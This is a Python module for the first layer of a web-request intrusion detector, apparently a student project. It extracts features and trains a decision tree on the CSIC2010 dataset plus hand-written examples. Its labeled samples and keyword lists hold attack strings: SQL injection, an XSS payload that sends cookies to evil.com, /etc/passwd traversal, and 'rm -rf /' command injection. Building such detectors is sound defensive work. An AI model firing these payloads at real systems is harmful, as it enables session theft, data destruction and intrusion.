"""
LAYER 1: PAYLOAD / REQUEST ANALYSIS
====================================
This layer looks at the CONTENT of a web request (form input, URL param,
API body, etc.) and decides if it looks malicious (SQLi, XSS, path
traversal, command injection, etc.) or normal.

How it works (step by step):
1. We take a raw request string (e.g. what a user typed into a form).
2. We turn that string into a small set of NUMBERS (features) that a
   model can understand -- this is called "feature extraction".
3. We train a Decision Tree on labeled examples (malicious=1, normal=0).
4. Given a NEW request, the model outputs a risk score between 0 and 1.

Two ways to train:
  - train_payload_model()            -- tiny 11-row hand-written sample
  - train_payload_model_from_csic()  -- REAL CSIC2010 HTTP dataset,
    blended with generic (non-CSIC) examples for better generalization
"""

import re
import math
import os
from collections import Counter
from urllib.parse import unquote_plus
from sklearn.tree import DecisionTreeClassifier
from sklearn.model_selection import train_test_split
from sklearn.metrics import accuracy_score, classification_report
import numpy as np


# -----------------------------------------------------------------
# STEP 1: Turn a raw request string into numeric features
# -----------------------------------------------------------------
def shannon_entropy(s: str) -> float:
    """
    Measures how 'random' a string looks, on a scale roughly 0-4.5
    for normal text/URLs. Encoded/obfuscated attack payloads
    (base64, hex, randomized tokens) tend to have HIGH entropy
    compared to normal words and sentences.
    """
    if not s:
        return 0.0
    counts = Counter(s)
    length = len(s)
    probabilities = [count / length for count in counts.values()]
    entropy = -sum(p * math.log2(p) for p in probabilities)
    return round(entropy, 3)


def extract_features(request_str: str) -> list:
    """
    Converts a request string into numeric features.
    Each feature captures something attackers commonly do.
    """
    for _ in range(5):
        decoded = unquote_plus(request_str)
        if decoded == request_str:
            break
        request_str = decoded
    length = len(request_str)
    lower_req = request_str.lower()

    # ratio of special characters (', ", <, >, ;, =, -- etc.)
    special_chars = re.findall(r"[\'\"<>;=\-#]", request_str)
    special_char_ratio = len(special_chars) / max(length, 1)

    # --- keyword COUNT instead of just a yes/no flag ---
    # a request with 3 SQL keywords is riskier than one with just 1
    sql_keywords = ["select", "union", "or 1=1", "drop", "insert", "--"]
    sql_keyword_count = sum(lower_req.count(k) for k in sql_keywords)

    xss_keywords = ["<script", "onerror", "javascript:", "alert("]
    xss_keyword_count = sum(lower_req.count(k) for k in xss_keywords)

    # count of digits (long digit strings can indicate encoded payloads)
    digit_count = sum(c.isdigit() for c in request_str)

    # --- entropy: flags randomized/encoded/obfuscated payloads ---
    entropy = shannon_entropy(request_str)

    # --- path traversal: "../", encoded variants like %2e%2e, ..%2f ---
    path_traversal_patterns = ["../", "..\\", "%2e%2e", "..%2f", "%2e%2e%2f"]
    path_traversal_count = sum(lower_req.count(p) for p in path_traversal_patterns)

    # --- command injection: shell metacharacters combined with common
    #     shell commands (the metacharacter alone is too common/noisy,
    #     so we only count it when a shell-like command word is present) ---
    shell_commands = ["cat ", "wget", "curl", "bash", "chmod", "rm -rf", "nc ", "/etc/passwd"]
    has_shell_command = any(cmd in lower_req for cmd in shell_commands)
    shell_metachars = [";", "|", "&&", "`"]
    shell_metachar_count = sum(lower_req.count(c) for c in shell_metachars)
    command_injection_count = shell_metachar_count if has_shell_command else 0

    # --- param count: number of parameters in the request (very high
    #     or unusual parameter counts can indicate a malformed/abnormal
    #     request, e.g. parameter-pollution style attacks) ---
    param_count = request_str.count("&") + (1 if "=" in request_str else 0)

    return [length, special_char_ratio, sql_keyword_count, xss_keyword_count,
            digit_count, entropy, path_traversal_count, command_injection_count,
            param_count]


# -----------------------------------------------------------------
# STEP 2: A tiny labeled training set (fallback / quick demo only)
# -----------------------------------------------------------------
SAMPLE_REQUESTS = [
    # (request text, label)  -- label: 1 = malicious, 0 = normal
    ("username=john&password=hunter2", 0),
    ("search?q=laptop+under+50000", 0),
    ("comment=I really liked this product!", 0),
    ("email=jane@example.com&subject=hello", 0),
    ("id=105", 0),
    ("username=admin' OR 1=1 --", 1),
    ("comment=<script>alert('xss')</script>", 1),
    ("id=1; DROP TABLE users;", 1),
    ("search?q=<img src=x onerror=alert(1)>", 1),
    ("login=admin' UNION SELECT password FROM users--", 1),
    ("payload=JGVjaG8gJChjYXQgL2V0Yy9wYXNzd2Q=", 1),  # base64-encoded shell command, high entropy
]

# -----------------------------------------------------------------
# GENERIC (non-CSIC) examples -- blended into CSIC training below.
#
# CSIC2010 is entirely one Spanish e-commerce site's traffic
# (tienda1/... URLs, product names, etc). A model trained ONLY on
# that data can become overconfident on anything structurally
# different -- e.g. a plain "username=...&password=..." login from
# a totally different app got misclassified as malicious (risk 1.0)
# in testing, even though it's harmless. Mixing in a broader set of
# ordinary, everyday requests (and a few generic attack patterns)
# teaches the model that "not from tienda1" isn't itself suspicious.
# -----------------------------------------------------------------
GENERIC_EXTRA_REQUESTS = [
    # ---- generic benign requests across many kinds of apps ----
    ("username=john&password=mypassword123", 0),
    ("username=sarah_k&password=Summer2024!", 0),
    ("email=alex.morgan@gmail.com&password=Blueberry88", 0),
    ("GET /api/users/42", 0),
    ("GET /products?category=shoes&sort=price_asc", 0),
    ("GET /search?q=wireless+headphones", 0),
    ("GET /blog/posts/how-to-bake-bread", 0),
    ("POST /contact?name=Priya+Nair&message=Hi+there,+I+had+a+question+about+shipping", 0),
    ("GET /profile/settings?tab=notifications", 0),
    ("POST /cart/add?product_id=881&quantity=2", 0),
    ("GET /orders/history?page=1", 0),
    ("POST /comments?post_id=12&text=Great+article,+thanks+for+sharing!", 0),
    ("GET /weather?city=Bengaluru&units=metric", 0),
    ("POST /newsletter/subscribe?email=meera.k@example.com", 0),
    ("GET /docs/api-reference#authentication", 0),
    ("username=devteam&password=Passw0rd_2024", 0),
    ("GET /dashboard?range=last_30_days", 0),
    ("POST /feedback?rating=5&comment=Loved+the+new+update", 0),
    ("GET /events?location=chennai&date=2026-09-10", 0),
    ("POST /login?remember_me=true&username=rahul_p&password=Kn0wledge!", 0),

    # ---- generic attacks, in non-CSIC-style app contexts, so the
    #      model learns the KEYWORD/ENTROPY signal generalizes too ----
    ("username=admin&password=' OR '1'='1", 1),
    ("GET /search?q=<script>fetch('http://evil.com/steal?c='+document.cookie)</script>", 1),
    ("GET /users?id=1 UNION SELECT username,password FROM accounts--", 1),
    ("POST /comments?text=<img src=x onerror=alert(document.cookie)>", 1),
    ("GET /files?path=../../../../etc/passwd", 1),
    ("POST /login?username=admin'--&password=x", 1),
    ("GET /profile?id=5; DROP TABLE users;--", 1),
    ("POST /upload?filename=shell.php%00.jpg", 1),
    ("GET /ping?host=127.0.0.1;cat /etc/passwd", 1),
    ("POST /run?cmd=test.sh && rm -rf /", 1),
]


# -----------------------------------------------------------------
# STEP 3: Train the model
# -----------------------------------------------------------------
def train_payload_model():
    """Trains on the tiny 11-row sample set (kept for quick demos/testing)."""
    X = [extract_features(req) for req, label in SAMPLE_REQUESTS]
    y = [label for req, label in SAMPLE_REQUESTS]

    model = DecisionTreeClassifier(max_depth=4, random_state=42)
    model.fit(X, y)
    return model


def train_payload_model_from_csic(data_dir: str = "data", max_normal: int = 3000,
                                    max_anomalous: int = 3000, verbose: bool = True,
                                    blend_generic_examples: bool = True):
    """
    Trains Layer 1 on the REAL CSIC2010 dataset instead of the tiny
    sample set. Splits into train/test so we can report real accuracy
    numbers -- useful for your evaluation section.

    blend_generic_examples=True adds GENERIC_EXTRA_REQUESTS into the
    TRAINING split only (never the test split, so evaluation numbers
    stay an honest measure of CSIC-domain performance). This is what
    fixes the earlier problem of confidently misclassifying ordinary,
    non-CSIC-style requests (e.g. a plain login) as malicious.

    Falls back to the tiny sample set if the CSIC2010 files aren't
    found in data_dir (e.g. if you haven't downloaded them yet).
    """
    normal_path = os.path.join(data_dir, "normalTrafficTraining.txt")
    anomalous_path = os.path.join(data_dir, "anomalousTrafficTest.txt")

    if not (os.path.exists(normal_path) and os.path.exists(anomalous_path)):
        if verbose:
            print(f"[!] CSIC2010 files not found in '{data_dir}/' -- "
                  f"falling back to the tiny sample dataset.")
        return train_payload_model()

    from csic_parser import build_csic_dataset
    dataset = build_csic_dataset(data_dir, max_normal=max_normal, max_anomalous=max_anomalous)

    X = [extract_features(req) for req, label in dataset]
    y = [label for req, label in dataset]

    X_train, X_test, y_train, y_test = train_test_split(
        X, y, test_size=0.2, random_state=42, stratify=y
    )

    if blend_generic_examples:
        extra_X = [extract_features(req) for req, label in GENERIC_EXTRA_REQUESTS]
        extra_y = [label for req, label in GENERIC_EXTRA_REQUESTS]
        X_train = X_train + extra_X
        y_train = y_train + extra_y

    model = DecisionTreeClassifier(max_depth=8, random_state=42)
    model.fit(X_train, y_train)

    if verbose:
        y_pred = model.predict(X_test)
        acc = accuracy_score(y_test, y_pred)
        blend_note = " (+ generic examples blended in)" if blend_generic_examples else ""
        print(f"[Layer 1] Trained on {len(X_train)} requests{blend_note}, "
              f"tested on {len(X_test)} CSIC-only requests.")
        print(f"[Layer 1] Test accuracy: {acc:.3f}")
        print(classification_report(y_test, y_pred, target_names=["normal", "malicious"]))

    return model


# -----------------------------------------------------------------
# STEP 4: Use the model to score a NEW request
# -----------------------------------------------------------------
def predict_payload_risk(model, request_str: str) -> dict:
    """
    Returns a dict with the risk score (0-1) and which features
    contributed most -- this feeds into the explainability layer later.
    """
    features = extract_features(request_str)
    # predict_proba gives [P(normal), P(malicious)]
    proba = model.predict_proba([features])[0]
    risk_score = proba[1]  # probability it's malicious

    feature_names = ["length", "special_char_ratio", "sql_keyword_count",
                      "xss_keyword_count", "digit_count", "entropy",
                      "path_traversal_count", "command_injection_count", "param_count"]
    feature_values = dict(zip(feature_names, features))

    return {
        "risk_score": round(float(risk_score), 3),
        "features": feature_values
    }


# -----------------------------------------------------------------
# Quick test if you run this file directly
# -----------------------------------------------------------------
if __name__ == "__main__":
    print("=" * 70)
    print("Training on REAL CSIC2010 dataset...")
    model = train_payload_model_from_csic(data_dir="data", max_normal=3000, max_anomalous=3000)
    print("=" * 70)

    test_requests = [
        "username=john&password=mypassword123",
        "id=1' OR '1'='1",
        "comment=<script>document.location='http://evil.com'</script>",
        "id=2&cantidad=';DROP TABLE usuarios;SELECT * FROM datos WHERE nombre LIKE '%",
        "GET /files?path=../../../../etc/passwd",
        "GET /ping?host=127.0.0.1;cat /etc/passwd",
    ]

    for req in test_requests:
        result = predict_payload_risk(model, req)
        print(f"Request: {req}")
        print(f"  -> Risk score: {result['risk_score']}")
        print(f"  -> Features:   {result['features']}\n")
